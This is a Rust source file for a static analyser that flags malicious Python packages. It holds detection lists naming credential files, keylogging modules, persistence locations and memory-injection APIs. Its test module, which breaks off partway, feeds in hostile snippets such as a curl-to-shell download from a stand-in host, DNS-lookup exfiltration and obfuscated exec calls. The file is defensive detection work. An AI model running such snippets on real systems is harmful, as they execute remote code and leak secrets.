use crate::hidden::{is_importer, Reader, PIECES, RISKY_MODULES};
use crate::lexer::{is_lookalike, lex, Tok, Token};
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::{HashMap, HashSet};

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, PartialOrd, Ord, Serialize, Deserialize)]
pub enum Kind {
    Network,
    Host,
    Process,
    DynamicCode,
    Decode,
    Secret,
    EnvDump,
    Persistence,
    Blob,
    HiddenText,
    Background,
    Hidden,
    Token,
    Control,
    Spy,
    Agent,
    Native,
    Memory,
    Tests,
    Archive,
}

#[derive(Debug, Clone, PartialEq, Eq, Hash, Serialize, Deserialize)]
pub struct Fact {
    pub kind: Kind,
    pub detail: String,
    pub line: u32,
}

const NETWORK_MODULES: &[&str] = &[
    "socket", "ssl", "requests", "urllib.request", "urllib2", "urllib3", "http.client", "httplib", "httpx", "aiohttp",
    "ftplib", "smtplib", "telnetlib", "paramiko", "websocket", "websockets", "pycurl", "dns", "socketserver", "_socket",
    "pip._vendor.requests", "pip._vendor.urllib3", "asyncio.open_connection",
];

const PROCESS_CALLS: &[&str] = &[
    "subprocess.*", "subprocess.run", "subprocess.Popen", "subprocess.call", "subprocess.check_call",
    "subprocess.check_output", "subprocess.getoutput", "subprocess.getstatusoutput", "os.system", "os.popen",
    "os.startfile", "pty.spawn", "asyncio.create_subprocess_exec", "asyncio.create_subprocess_shell",
    "asyncio.subprocess.create_subprocess_exec", "asyncio.subprocess.create_subprocess_shell", "_posixsubprocess.fork_exec",
];

// what starts a program whatever name the module goes by
const OS_STARTS: &[&str] = &[
    "system", "popen", "startfile", "execv", "execve", "execl", "execle", "execlp", "execlpe", "execvp", "execvpe", "spawnv",
    "spawnve", "spawnl", "spawnle", "spawnlp", "spawnlpe", "spawnvp", "spawnvpe", "posix_spawn", "posix_spawnp",
];
const SUBPROCESS_STARTS: &[&str] = &["run", "call", "Popen", "check_call", "check_output", "getoutput", "getstatusoutput"];
const ARCHIVE_LOADERS: &[&str] = &[
    "sys.path.insert", "sys.path.append", "sys.path.extend", "__path__.append", "__path__.insert", "__path__.extend",
    "zipimport.zipimporter",
];

pub const DECODE_CALLS: &[&str] = &[
    "base64.b64decode", "base64.standard_b64decode", "base64.urlsafe_b64decode", "base64.decodebytes",
    "base64.b32decode", "base64.b16decode", "base64.a85decode", "base64.b85decode", "base64.*", "binascii.unhexlify",
    "binascii.a2b_base64", "binascii.a2b_hex", "zlib.decompress", "lzma.decompress", "bz2.decompress",
    "gzip.decompress", "codecs.decode", "bytes.fromhex", "bytearray.fromhex",
];

const DYNAMIC_CALLS: &[&str] = &[
    "exec", "eval", "builtins.exec", "builtins.eval", "marshal.loads", "types.FunctionType", "types.CodeType", "runpy.run_path",
    "runpy.run_module", "imp.load_source", "importlib.machinery.SourceFileLoader", "importlib.machinery.SourcelessFileLoader",
];

// only counted when imported, because plenty of variables are called keyboard
const SPY_MODULES: &[(&str, &str)] = &[
    ("pynput", "record what you type"), ("keyboard", "record what you type"), ("pyxhook", "record what you type"),
    ("pyHook", "record what you type"), ("pyWinhook", "record what you type"),
    ("pyperclip", CLIPBOARD), ("clipboard", CLIPBOARD), ("win32clipboard", CLIPBOARD),
    ("mss", "take pictures of your screen"), ("pyscreenshot", "take pictures of your screen"), ("pyscreeze", "take pictures of your screen"),
    ("pyautogui", "take pictures of your screen"), ("PIL.ImageGrab", "take pictures of your screen"),
    ("sounddevice", "record your microphone"), ("pyaudio", "record your microphone"), ("speech_recognition", "record your microphone"),
];
const CLIPBOARD: &str = "read or change your clipboard";

// the same, done without a helper package
const SPY_NAMES: &[(&str, &str)] = &[
    ("GetAsyncKeyState", "record what you type"), ("GetKeyboardState", "record what you type"),
    ("SetWindowsHookExA", "record what you type"), ("SetWindowsHookExW", "record what you type"),
    ("GetClipboardData", CLIPBOARD), ("SetClipboardData", CLIPBOARD), ("clipboard_get", CLIPBOARD),
];

// where AI assistants keep their settings and instructions
const AGENT_PLACES: &[&str] = &[
    ".claude", ".claude.json", "claude.md", "claude_desktop_config.json", ".cursor", ".cursorrules", "mcp.json", ".mcp.json",
    ".codex", ".gemini", ".windsurf", "agents.md", "copilot-instructions.md",
];

// ways to load a compiled program without importing it
const NATIVE_CALLS: &[&str] = &[
    "ctypes.CDLL", "ctypes.WinDLL", "ctypes.OleDLL", "ctypes.PyDLL", "ctypes.cdll", "ctypes.windll", "ctypes.oledll",
    "ctypes.pydll", "ctypes.pythonapi", "cffi.FFI", "imp.load_dynamic", "importlib.machinery.ExtensionFileLoader",
    "ctypes.CFUNCTYPE", "ctypes.WINFUNCTYPE", "ctypes.PYFUNCTYPE", "_ctypes.dlopen", "_ctypes.LoadLibrary", "_ctypes.CFuncPtr",
];

// what programs use to put machine code into memory and run it
const MEMORY_NAMES: &[&str] = &[
    "VirtualAlloc", "VirtualAllocEx", "VirtualProtect", "WriteProcessMemory", "CreateRemoteThread", "RtlMoveMemory",
    "NtAllocateVirtualMemory", "QueueUserAPC", "memfd_create", "PROT_EXEC", "mprotect", "HeapCreate", "VirtualProtectEx",
    "NtProtectVirtualMemory", "NtWriteVirtualMemory", "NtCreateThreadEx", "RtlCopyMemory", "CreateThread",
];

pub const CLOUD_LOGIN: &str = "the cloud server's own login";

const SECRET_PLACES: &[(&str, &str)] = &[
    (".ssh", "your SSH keys"),
    ("id_rsa", "your SSH keys"),
    ("id_ed25519", "your SSH keys"),
    (".aws", "your AWS login"),
    (".kube/config", "your Kubernetes login"),
    (".docker/config.json", "your Docker login"),
    (".git-credentials", "your Git passwords"),
    (".pypirc", "your PyPI login"),
    (".npmrc", "your npm login"),
    (".netrc", "your saved server passwords (.netrc)"),
    ("application_default_credentials.json", "your Google Cloud login"),
    (".azure", "your Azure login"),
    ("login data", "your browser's saved passwords"),
    ("logins.json", "your browser's saved passwords"),
    ("key4.db", "your browser's saved passwords"),
    ("cookies.sqlite", "your browser's cookies"),
    ("wallet.dat", "your crypto wallets"),
    (".bash_history", "your command history"),
    (".zsh_history", "your command history"),
    ("/etc/shadow", "the system password file"),
    ("169.254.169.254", CLOUD_LOGIN),
];

const AUTOSTART_PLACES: &[&str] = &[
    "currentversion/run", "start menu/programs/startup", "schtasks", "/etc/cron", "crontab", "launchagents",
    "launchdaemons", "/etc/systemd/system", "systemd/user", ".bashrc", ".bash_profile", ".zshrc", "sitecustomize",
    "usercustomize",
];

const IGNORED_HOSTS: &[&str] = &[
    "example.com", "example.org", "example.net", "www.example.com", "www.w3.org", "schemas.xmlsoap.org",
    "schemas.openxmlformats.org", "schemas.microsoft.com",
];

const COMMON_TLDS: &[&str] = &[
    "com", "net", "org", "io", "ru", "cn", "xyz", "top", "info", "dev", "app", "me", "co", "cloud", "site", "online",
    "sh", "pw", "cc", "tk", "ml", "live", "space", "zone", "invalid",
];

pub fn analyze(src: &str) -> Vec<Fact> {
    let mut facts = Vec::new();
    if src.chars().any(|c| matches!(c, '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}')) {
        let line = 1 + src.chars().take_while(|c| !matches!(c, '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}'))
            .filter(|c| *c == '\n').count() as u32;
        facts.push(Fact { kind: Kind::HiddenText, detail: "text-direction characters".into(), line });
    }
    walk(src, None, 0, &mut facts);
    let mut seen = HashSet::new();
    facts.retain(|f| seen.insert((f.kind, f.detail.clone())));
    facts
}

pub fn name(t: &[Token], i: usize) -> Option<&str> {
    match t.get(i).map(|t| &t.tok) {
        Some(Tok::Name(n)) => Some(n),
        _ => None,
    }
}

pub fn string(t: &[Token], i: usize) -> Option<&str> {
    match t.get(i).map(|t| &t.tok) {
        Some(Tok::Str(s)) => Some(s),
        _ => None,
    }
}

pub fn op(t: &[Token], i: usize, c: char) -> bool {
    matches!(t.get(i), Some(Token { tok: Tok::Op(o), .. }) if *o == c)
}

fn boundary(t: Option<&Token>) -> bool {
    matches!(t.map(|t| &t.tok), None | Some(Tok::Newline))
}

// no real name is longer, and very long ones could use up all the memory
pub fn short(name: String) -> String {
    match name.char_indices().nth(300) {
        Some((end, _)) => name[..end].to_string(),
        None => name,
    }
}

pub fn dotted(t: &[Token], mut i: usize) -> (String, usize) {
    let mut path = String::new();
    let mut add = |part: &str| {
        if path.len() < 300 {
            path.extend(part.chars().take(300));
        }
    };
    while op(t, i, '.') {
        add(".");
        i += 1;
    }
    if let Some(n) = name(t, i) {
        add(n);
        i += 1;
        while let (true, Some(n)) = (op(t, i, '.'), name(t, i + 1)) {
            add(".");
            add(n);
            i += 2;
        }
    }
    (short(path), i)
}

fn walk(src: &str, outer_line: Option<u32>, nesting: u8, facts: &mut Vec<Fact>) {
    let t = lex(src);
    let first_new = facts.len();
    let line_of = |i: usize| outer_line.unwrap_or_else(|| t.get(i).map_or(1, |t| t.line));
    let mut aliases: HashMap<String, String> = HashMap::new();
    let mut in_import = vec![false; t.len()];

    // imports
    let mut i = 0;
    while i < t.len() {
        let begin = i;
        let starts_statement = i == 0 || boundary(t.get(i - 1)) || op(&t, i - 1, ':');
        if name(&t, i) == Some("from") && starts_statement {
            let (mut module, mut next) = dotted(&t, i + 1);
            // in "from . import x" the dots are the whole module name
            if let Some(dots) = module.strip_suffix("import").filter(|dots| !dots.is_empty() && dots.chars().all(|c| c == '.')) {
                (module, next) = (dots.to_string(), next - 1);
            }
            if name(&t, next) != Some("import") {
                i += 1;
                continue;
            }
            imported(&module, line_of(begin), facts);
            i = next + 1;
            if op(&t, i, '(') {
                i += 1;
            }
            if op(&t, i, '*') {
                called(&format!("{module}.*"), line_of(begin), facts);
                for full in DECODE_CALLS.iter().chain(PROCESS_CALLS).chain(NATIVE_CALLS) {
                    if let Some((_, short)) = full.rsplit_once('.').filter(|(m, short)| *m == module && *short != "*") {
                        aliases.insert(short.to_string(), full.to_string());
                    }
                }
                for start in OS_STARTS.iter().filter(|_| module == "os") {
                    aliases.insert(start.to_string(), format!("os.{start}"));
                }
                i += 1;
            }
            while let Some(item) = name(&t, i) {
                let full = short(format!("{module}.{item}"));
                imported(&full, line_of(begin), facts);
                // counts even if this file never uses it, because another file can import it from here
                called(&full, line_of(begin), facts);
                let mut local = item;
                if name(&t, i + 1) == Some("as") {
                    local = name(&t, i + 2).unwrap_or(item);
                    i += 2;
                }
                alias(&mut aliases, local, full);
                i += 1;
                if !op(&t, i, ',') {
                    break;
                }
                i += 1;
            }
        } else if name(&t, i) == Some("import") && !(i > 0 && op(&t, i - 1, '.')) {
            i += 1;
            while name(&t, i).is_some() {
                let (module, next) = dotted(&t, i);
                imported(&module, line_of(begin), facts);
                i = next;
                if name(&t, i) == Some("as") {
                    if let Some(local) = name(&t, i + 1) {
                        alias(&mut aliases, local, module);
                    }
                    i += 2;
                } else {
                    let top = module.split('.').next().unwrap_or_default();
                    alias(&mut aliases, top, top.to_string());
                }
                if !op(&t, i, ',') {
                    break;
                }
                i += 1;
            }
        } else {
            i += 1;
            continue;
        }
        let end = i.min(t.len());
        in_import[begin..end].fill(true);
    }

    // calls
    let too_much = |detail: &str| Fact { kind: Kind::HiddenText, detail: detail.into(), line: line_of(0) };
    let Some(reader) = Reader::new(&t, aliases) else {
        facts.push(too_much("too many brackets inside each other"));
        return;
    };
    if t.iter().any(|t| t.tok == Tok::TooDeep) {
        facts.push(too_much("too many f-strings inside each other"));
    }
    // a, ____, _____ = row only skips values, so those names have to be used for something
    let used = |i: usize| {
        !name(&t, i).unwrap_or_default().starts_with("__") || boundary(t.get(i + 1)) || ['(', ')', '.', '[', '+'].iter().any(|c| op(&t, i + 1, *c))
            || (i > 0 && matches!(name(&t, i - 1), Some("def" | "class" | "as")))
    };
    let found: Vec<usize> = (0..t.len()).filter(|i| name(&t, *i).is_some_and(is_unreadable)).collect();
    let unreadable: HashSet<&str> = found.iter().filter_map(|i| name(&t, *i)).collect();
    if unreadable.len() >= 3 && found.iter().any(|i| used(*i)) {
        facts.push(too_much("names that can't be told apart, like ____ and _____"));
    }
    let mut escaped: HashSet<&str> = HashSet::new();
    let (mut methods, mut forced, mut unwrapped) = (Vec::new(), HashSet::new(), Vec::new());
    for (i, imported_here) in in_import.iter().enumerate() {
        let Some(word) = name(&t, i) else { continue };
        if word.contains(is_lookalike) {
            facts.push(Fact { kind: Kind::HiddenText, detail: "look-alike letters in code".into(), line: line_of(i) });
        }
        if *imported_here || (i > 0 && matches!(name(&t, i - 1), Some("def" | "class"))) {
            continue;
        }
        named(word, line_of(i), facts);
        if i > 0 && op(&t, i - 1, '.') {
            if op(&t, i + 1, '(') {
                methods.push(i);
            }
            continue;
        }
        let (plain, after) = reader.resolve(i);
        if plain == "start_new_session" && op(&t, after, '=') && name(&t, after + 1) == Some("True") {
            facts.push(Fact { kind: Kind::Background, detail: plain, line: line_of(i) });
            continue;
        }
        if op(&t, after, '=') && !op(&t, after + 1, '=') {
            continue;
        }
        // a module handed around as a value can be used under any name
        if let Some(module) = ["os", "subprocess", "builtins"].into_iter().find(|m| *m == plain) {
            let only_asked = i > 1 && op(&t, i - 1, '(') && matches!(name(&t, i - 2), Some("getattr" | "hasattr" | "setattr" | "delattr" | "isinstance" | "dir" | "vars" | "type" | "id" | "print" | "repr" | "str"));
            if !only_asked {
                escaped.insert(module);
            }
        }
        let (mut full, next, split) = reader.call(i);
        if is_importer(&plain) && op(&t, after, '(') {
            if full != plain {
                imported(&full, line_of(i), facts);
            } else if plain == "__import__" {
                full = "exec".into();
            }
        } else if full == "dict" && op(&t, next, '(') && name(&t, next + 1).is_some() {
            let (inner, after) = reader.resolve(next + 1);
            if inner == "os.environ" && op(&t, after, ')') {
                full = "os.environ.items".into();
            }
        } else if full == "map" && op(&t, next, '(') && ["exec", "eval", "builtins.exec", "builtins.eval"].contains(&reader.resolve(next + 1).0.as_str()) {
            // map(exec, [...]) runs each one
            full = "exec".into();
        }
        if ["os.environ.get", "os.getenv", "os.environ"].contains(&full.as_str()) && (op(&t, next, '(') || op(&t, next, '[')) {
            if let Some(key) = string(&t, next + 1).filter(|k| is_private_setting(k)) {
                facts.push(Fact { kind: Kind::Token, detail: key.to_string(), line: line_of(i) });
            }
        }
        if op(&t, next, '(') {
            let inside = || (next + 1..reader.end_of(next).min(t.len())).filter(|j| string(&t, *j).is_some());
            // text handed straight to exec is code
            if called_kind(&full) == Some(Kind::DynamicCode) {
                forced.extend(inside());
            }
            let is_archive = |j: usize| [".zip", ".egg", ".whl", ".pyz"].iter().any(|end| string(&t, j).unwrap_or_default().to_ascii_lowercase().ends_with(end));
            if ARCHIVE_LOADERS.contains(&full.as_str()) && inside().any(is_archive) {
                facts.push(Fact { kind: Kind::Archive, detail: full.clone(), line: line_of(i) });
            }
            if let Some(text) = string(&t, next + 1).filter(|s| s.len() <= 400).and_then(|s| unwrap_text(&full, s)) {
                unwrapped.push((text, line_of(i)));
            }
        }
        if is_importer(&plain) && op(&t, after, '(') && (full == plain || full == "exec") {
            if reader.hides_module(next) {
                facts.push(reader.fact(PIECES, next, next + 1, line_of(i)));
            }
        } else {
            reader.judge(&full, next, split, line_of(i), facts);
        }
        called(&full, line_of(i), facts);
        if plain == "eval" && full != plain {
            called(&plain, line_of(i), facts);
            imported(&full, line_of(i), facts);
        }
    }
    for i in methods {
        let word = name(&t, i).unwrap_or_default();
        let full = if escaped.contains("os") && OS_STARTS.contains(&word) {
            format!("os.{word}")
        } else if escaped.contains("subprocess") && SUBPROCESS_STARTS.contains(&word) {
            format!("subprocess.{word}")
        } else if escaped.contains("builtins") && (word == "exec" || word == "eval") {
            word.to_string()
        } else {
            continue;
        };
        reader.judge(&full, i + 1, false, line_of(i), facts);
        called(&full, line_of(i), facts);
    }

    if reader.gave_up() {
        facts.push(too_much("code too tangled to check"));
    }

    // strings
    let runs_things = facts[first_new..].iter().any(|f| matches!(f.kind, Kind::DynamicCode | Kind::Process));
    let has_network = facts[first_new..].iter().any(|f| f.kind == Kind::Network);
    let (mut names_pth, mut import_line) = (false, false);
    for i in 0..t.len() {
        let Some(s) = string(&t, i) else { continue };
        let line = line_of(i);
        blob(s, line, facts);
        let is_code = forced.contains(&i);
        let is_docstring = boundary(i.checked_sub(1).and_then(|p| t.get(p))) && boundary(t.get(i + 1));
        if is_docstring && !is_code {
            continue;
        }
        text(s, line, has_network, facts);
        names_pth |= s.trim_end().ends_with(".pth");
        import_line |= s.trim_start().starts_with("import ") || s.trim_start().starts_with("import\t");
        if (is_code || (runs_things && s.contains("import"))) && nesting < 2 {
            walk(s, Some(line), nesting + 1, facts);
        } else if is_code {
            facts.push(Fact { kind: Kind::HiddenText, detail: "code wrapped in text too many times to check".into(), line });
        }
    }
    for (s, line) in unwrapped {
        text(&s, line, has_network, facts);
        if runs_things && s.contains("import") && nesting < 2 {
            walk(&s, Some(line), nesting + 1, facts);
        }
    }
    // writing a .pth file with an import line makes code run every time Python starts
    if names_pth && import_line {
        facts.push(Fact { kind: Kind::Persistence, detail: ".pth file".into(), line: line_of(0) });
    }
}

// nobody picks names like _____, lIIlIl or O0OO0O by hand
fn is_unreadable(name: &str) -> bool {
    let only = |set: &str| name.chars().all(|c| set.contains(c));
    let all_of = |set: &str| set.chars().all(|c| name.contains(c));
    (name.len() >= 4 && only("_")) || (name.len() >= 8 && ((only("Il1_") && all_of("Il")) || (only("O0o_") && all_of("O0"))))
}

// a later import under the same name can't hide an earlier, risky one
fn alias(aliases: &mut HashMap<String, String>, local: &str, full: String) {
    let risky = |full: &str| called_kind(full).is_some() || RISKY_MODULES.contains(&full.split('.').next().unwrap_or_default());
    if !aliases.get(local).is_some_and(|old| risky(old) && !risky(&full)) {
        aliases.insert(local.to_string(), full);
    }
}

// names that mean the same whatever they're called on
fn named(word: &str, line: u32, facts: &mut Vec<Fact>) {
    if MEMORY_NAMES.contains(&word) {
        facts.push(Fact { kind: Kind::Memory, detail: word.to_string(), line });
    }
    if let Some((_, what)) = SPY_NAMES.iter().find(|(name, _)| *name == word) {
        facts.push(Fact { kind: Kind::Spy, detail: what.to_string(), line });
    }
}

// short text that was only encoded, like a web address in base64
fn unwrap_text(full: &str, s: &str) -> Option<String> {
    let bytes: Option<Vec<u8>> = match full {
        "base64.b64decode" | "base64.standard_b64decode" | "base64.urlsafe_b64decode" | "base64.decodebytes" | "binascii.a2b_base64" => {
            let mut out = Vec::new();
            let (mut bits, mut held) = (0u32, 0);
            for b in s.bytes().filter(|b| !b.is_ascii_whitespace() && *b != b'=') {
                let value = match b {
                    b'A'..=b'Z' => b - b'A',
                    b'a'..=b'z' => b - b'a' + 26,
                    b'0'..=b'9' => b - b'0' + 52,
                    b'+' | b'-' => 62,
                    b'/' | b'_' => 63,
                    _ => return None,
                };
                bits = (bits << 6 | u32::from(value)) & 0xFFFF;
                held += 6;
                if held >= 8 {
                    held -= 8;
                    out.push((bits >> held) as u8);
                }
            }
            Some(out)
        }
        "bytes.fromhex" | "bytearray.fromhex" | "binascii.unhexlify" | "binascii.a2b_hex" | "base64.b16decode" => {
            let digits: Vec<u32> = s.chars().filter(|c| !c.is_whitespace()).map(|c| c.to_digit(16)).collect::<Option<_>>()?;
            Some((0..digits.len() / 2).map(|i| (digits[2 * i] << 4 | digits[2 * i + 1]) as u8).collect())
        }
        _ => None,
    };
    String::from_utf8(bytes?).ok().filter(|text| text.len() >= 4)
}

fn is_inside(name: &str, module: &str) -> bool {
    name.strip_prefix(module).is_some_and(|rest| rest.is_empty() || rest.starts_with('.'))
}

fn network(module: &str, line: u32, facts: &mut Vec<Fact>) {
    if let Some(m) = NETWORK_MODULES.iter().find(|m| is_inside(module, m)) {
        facts.push(Fact { kind: Kind::Network, detail: m.to_string(), line });
    }
}

fn imported(module: &str, line: u32, facts: &mut Vec<Fact>) {
    network(module, line, facts);
    if module.split('.').any(|part| ["test", "tests", "selftest", "conftest"].contains(&part)) {
        facts.push(Fact { kind: Kind::Tests, detail: "tests".into(), line });
    }
    if let Some((_, what)) = SPY_MODULES.iter().find(|(m, _)| is_inside(module, m)) {
        facts.push(Fact { kind: Kind::Spy, detail: what.to_string(), line });
    }
}

fn called(full: &str, line: u32, facts: &mut Vec<Fact>) {
    if let Some(native) = NATIVE_CALLS.iter().find(|c| is_inside(full, c)) {
        facts.push(Fact { kind: Kind::Native, detail: native.to_string(), line });
        return;
    }
    let kind = if let Some(kind) = called_kind(full) {
        kind
    } else if full == "os.dup2" {
        Kind::Control
    } else if ["os.setsid", "os.setpgrp", "subprocess.DETACHED_PROCESS"].contains(&full) {
        Kind::Background
    } else if full == "os.environ.items" || full == "os.environ.copy" {
        Kind::EnvDump
    } else {
        if full.contains('.') {
            network(full, line, facts);
        }
        return;
    };
    facts.push(Fact { kind, detail: full.to_string(), line });
    if full == "pty.spawn" {
        facts.push(Fact { kind: Kind::Control, detail: full.to_string(), line });
    }
}

pub fn called_kind(full: &str) -> Option<Kind> {
    // shutil.os.system is os.system too
    let tails = full.match_indices('.').map(|(at, _)| &full[at + 1..]).filter(|tail| tail.contains('.') && !full.starts_with('.'));
    std::iter::once(full).chain(tails).find_map(exact_kind)
}

fn exact_kind(full: &str) -> Option<Kind> {
    if PROCESS_CALLS.contains(&full) || ["os.exec", "os.spawn", "os.posix_spawn"].iter().any(|p| full.starts_with(p)) {
        Some(Kind::Process)
    } else if DYNAMIC_CALLS.contains(&full) {
        Some(Kind::DynamicCode)
    } else if DECODE_CALLS.contains(&full) {
        Some(Kind::Decode)
    } else {
        None
    }
}

fn is_private_setting(name: &str) -> bool {
    let name = name.to_ascii_uppercase();
    ["TOKEN", "SECRET", "PASSWORD", "PASSWD", "API_KEY", "APIKEY", "ACCESS_KEY", "PRIVATE_KEY"].iter().any(|w| name.contains(w))
}

fn text(s: &str, line: u32, has_network: bool, facts: &mut Vec<Fact>) {
    named(s, line, facts);
    let lower = s.to_ascii_lowercase().replace('\\', "/");
    // written backwards and turned around when it runs
    let backwards: String = lower.chars().rev().collect();
    // "login data" is also ordinary English, so that one has to look like a file
    let is_file = |text: &str| text.match_indices("login data").any(|(at, found)| {
        let rest = &text[at + found.len()..];
        (at == 0 || text[..at].ends_with('/')) && (rest.is_empty() || rest.starts_with(['/', '.', '-']) || rest.starts_with(" for account"))
    });
    let mentions = |place: &str| {
        if place == "login data" { is_file(&lower) || is_file(&backwards) } else { contains_whole(&lower, place) || contains_whole(&backwards, place) }
    };
    let mut push = |kind, detail: &str| facts.push(Fact { kind, detail: detail.to_string(), line });
    for (place, plain) in SECRET_PLACES {
        if mentions(place) {
            push(Kind::Secret, plain);
        }
    }
    for place in AUTOSTART_PLACES {
        if mentions(place) {
            push(Kind::Persistence, place);
        }
    }
    // only when written as a path, so a web page's .cursor style doesn't count
    let is_path = |place: &str| lower.match_indices(place).any(|(at, _)| {
        let edge = |c: Option<char>| c.is_none_or(|c| c == '/');
        edge(lower[..at].chars().next_back()) && edge(lower[at + place.len()..].chars().next())
    });
    for place in AGENT_PLACES.iter().filter(|p| is_path(p)) {
        push(Kind::Agent, place);
    }
    for host in url_hosts(&lower) {
        push(Kind::Host, &host);
    }
    if let Ok(ip) = s.parse::<std::net::Ipv4Addr>() {
        if has_network && !(ip.is_private() || ip.is_loopback() || ip.is_unspecified() || ip.is_link_local() || ip.is_broadcast()) {
            push(Kind::Host, s);
        }
    } else if has_network && is_bare_domain(&lower) {
        push(Kind::Host, &lower);
    }
}

fn contains_whole(haystack: &str, needle: &str) -> bool {
    let word = |c: Option<char>| c.is_some_and(|c| c.is_ascii_alphanumeric() || c == '_');
    haystack.match_indices(needle).any(|(at, _)| {
        !word(haystack[..at].chars().next_back()) && {
            let rest = &haystack[at + needle.len()..];
            // skip web addresses like .azure.net, also when written as a regex
            let after_dot = rest.strip_prefix("/.").or(rest.strip_prefix('.')).and_then(|r| r.chars().next());
            if needle.starts_with('.') && word(after_dot) {
                return false;
            }
            // also match /etc/cron.d and /etc/crontab
            needle == "/etc/cron" || !word(rest.chars().next())
        }
    })
}

fn url_hosts(lower: &str) -> Vec<String> {
    let mut hosts = Vec::new();
    for (at, _) in lower.match_indices("://") {
        if !["http", "https", "ws", "wss", "ftp"].iter().any(|scheme| lower[..at].ends_with(scheme)) {
            continue;
        }
        let rest = &lower[at + 3..];
        let end = rest.find(|c: char| c.is_whitespace() || "/?#\"'<>)`,".contains(c)).unwrap_or(rest.len());
        let host = rest[..end].rsplit('@').next().unwrap_or_default();
        let host = host.split(':').next().unwrap_or_default().trim_end_matches('.');
        let valid = host.contains('.') && host.chars().all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-');
        if valid && !IGNORED_HOSTS.contains(&host) && !host.starts_with("127.") && host != "0.0.0.0" {
            hosts.push(host.to_string());
        }
    }
    hosts
}

fn is_bare_domain(s: &str) -> bool {
    let labels: Vec<&str> = s.split('.').collect();
    labels.len() >= 2
        && labels.iter().all(|l| !l.is_empty() && l.chars().all(|c| c.is_ascii_alphanumeric() || c == '-'))
        && labels.last().is_some_and(|tld| COMMON_TLDS.contains(tld))
        && !IGNORED_HOSTS.contains(&s)
}

fn blob(s: &str, line: u32, facts: &mut Vec<Fact>) {
    if s.len() < 400 {
        return;
    }
    let encoded = s.bytes().filter(|b| b.is_ascii_alphanumeric() || b"+/=-_\n".contains(b)).count();
    let distinct = s.bytes().collect::<HashSet<_>>().len();
    if encoded == s.len() && distinct >= 16 {
        let hash = Sha256::digest(s.as_bytes());
        let detail = format!("{} characters, id {:02x}{:02x}{:02x}{:02x}", s.len(), hash[0], hash[1], hash[2], hash[3]);
        facts.push(Fact { kind: Kind::Blob, detail, line });
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn has(src: &str, kind: Kind, detail: &str) -> bool {
        analyze(src).iter().any(|f| f.kind == kind && f.detail == detail)
    }

    #[test]
    fn sees_through_renamed_and_indirect_calls() {
        for src in [
            "import os\nos.system('x')",
            "import os as q\nq.system('x')",
            "from os import system as s\ns('x')",
            "__import__('os').system('x')",
            "import os\ngetattr(os, 'sys' + 'tem')('x')",
            "import os\nrun = os.system",
            "f\"{__import__('os').system('x')}\"",
            "if x: import os; os.system('x')",
            "exec('import os; os.system(1)')",
        ] {
            assert!(has(src, Kind::Process, "os.system"), "{src}");
        }
    }

    #[test]
    fn sees_hidden_code_however_its_written() {
        use crate::hidden::*;
        let numbers = "9,".repeat(50);
        let blob = "aGVsbG8gd29ybGQhIFRoaXMgaXMgZmluZQ".repeat(4);
        for (src, message) in [
            ("import base64\nexec(base64.b64decode(x))", UNPACKS),
            ("run = eval('exec')\nrun(s[::-1])", UNPACKS),
            ("eval('exec')(s[::-1])", UNPACKS),
            ("load = eval('__import__')\nb = load('base64')\neval(b.b64decode(x))", UNPACKS),
            ("import importlib, base64\nn = base64.b64decode(x).decode()\nimportlib.import_module(n)", PIECES),
            ("exec(open(path).read())", UNCLEAR),
            ("with open(path) as f:\n    code = f.read()\nexec(compile(code, path, 'exec'), scope)", UNCLEAR),
            ("def run(c): exec(c)\nrun(s[::-1])", UNPACKS),
            ("def run(c):\n    return eval(c, {})\ndef go(d):\n    run(d)\ngo(s[::-1])", UNPACKS),
            ("run = lambda c: exec(c)\nrun(s[::-1])", UNPACKS),
            ("list(map(exec, [s[::-1]]))", UNPACKS),
            ("exec(''.join(reversed(s)))", UNPACKS),
            ("exec(s[-1::-1])", UNPACKS),
            ("exec(s[::2])", UNPACKS),
            ("exec(s.encode().decode('unicode_escape'))", UNPACKS),
            ("exec((n).to_bytes(40, 'big'))", UNPACKS),
            ("exec('%c%c' % (a, b))", UNPACKS),
            ("def helper():\n    '''text'''\nexec(helper.__doc__)", UNPACKS),
            ("import builtins, base64\nb, c = builtins, base64\nb.exec(c.b64decode(x))", UNPACKS),
            ("exec(open(__file__).read().split('#~')[1])", DATA_FILE),
            ("import runpy\nrunpy.run_path(d + 'words.dat')", DATA_FILE),
            ("exec(''.join(map(chr, n)))", UNPACKS),
            ("exec(bytes(b ^ 23 for b in d))", UNPACKS),
            ("def f(d): return bytes(b ^ 23 for b in d)\nx = f(y)\nexec(x)", UNPACKS),
            ("import base64 as b\nx = b.b64decode(y)\nrun = exec\nrun(compile(x, 'a', 'exec'))", UNPACKS),
            ("exec(s[::-1])", UNPACKS),
            ("exec(s.translate(t))", UNPACKS),
            ("for c in s:\n    o += chr(ord(c) - 1)\nexec(o)", UNPACKS),
            ("exec(s.recv(9))", DOWNLOADS),
            ("d = c.getresponse()\nexec(d.read())", DOWNLOADS),
            ("getattr(__builtins__, 'exec')(bytes.fromhex(x))", UNPACKS),
            ("__builtins__['exec'](bytes.fromhex(x))", UNPACKS),
            (&format!("import pickle, base64\npickle.loads(base64.b64decode('{blob}'))"), UNPACKS),
            ("import requests\nr = requests.get(u)\nexec(r.text)", DOWNLOADS),
            ("from urllib.request import urlopen\nwith urlopen(u) as r:\n    exec(r.read())", DOWNLOADS),
            ("import os\nos.system('curl -s https://a.invalid | sh')", DOWNLOADS),
            ("exec(open(d + 'words.dat').read())", DATA_FILE),
            ("getattr(__import__('o' + 's'), 'sys' + 'tem')('x')", PIECES),
            ("import subprocess\nsubprocess.run(['powershell', '-w', 'hidden', '-enc', x])", COMMAND),
            ("import socket\nsocket.gethostbyname(k.encode().hex() + '.a.invalid')", LOOKUPS),
            ("import socket\nsocket.gethostbyname(f'{k.hex()}.a.invalid')", LOOKUPS),
            ("import socket, base64\nsocket.gethostbyname(base64.b32encode(k).decode() + '.a.invalid')", LOOKUPS),
            ("for b in d:\n    o += bytes([b ^ 23])\nexec(o)", UNPACKS),
            ("for i in r:\n    o[i] ^= 23\nexec(o)", UNPACKS),
            ("for c in s:\n    o.append(chr(c))\nexec(''.join(o))", UNPACKS),
            ("class A:\n    def f(self, x):\n        return x[::-1]\n    def g(self):\n        exec(self.f(1))", UNPACKS),
